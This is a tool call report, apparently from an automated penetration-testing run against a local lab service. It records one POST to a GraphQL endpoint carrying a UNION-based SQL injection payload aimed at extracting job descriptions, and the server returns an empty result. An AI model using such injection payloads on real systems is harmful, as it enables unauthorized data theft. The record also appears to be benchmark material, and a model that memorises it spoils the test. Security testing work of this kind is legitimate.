# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: sqli_union_extract_description
- **Call ID**: 3Iiah91YKbTzooPZbmctTEiHMKT

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'''' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (332 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 100

{"query":"{ jobs(jobType: \"normal'' UNION SELECT id,2,description,4 FROM jobs-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 763ns, connect: 434.675µs, server: 5.541309ms, total: 6.517123ms
[info] response: HTTP/1.1 200 OK (body size: 22)
[info] request packet [size:332] saved to /home/djx/yakit-projects/temp/http-request-1948366655.txt
[info] response packet [size:147] saved to /home/djx/yakit-projects/temp/http-response-719508820.txt
[info] response packet (147 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:05:58 GMT
server: uvicorn
content-type: application/json
Content-Length: 22

{"data": {"jobs": []}}
``````````

## STDERR

(empty)
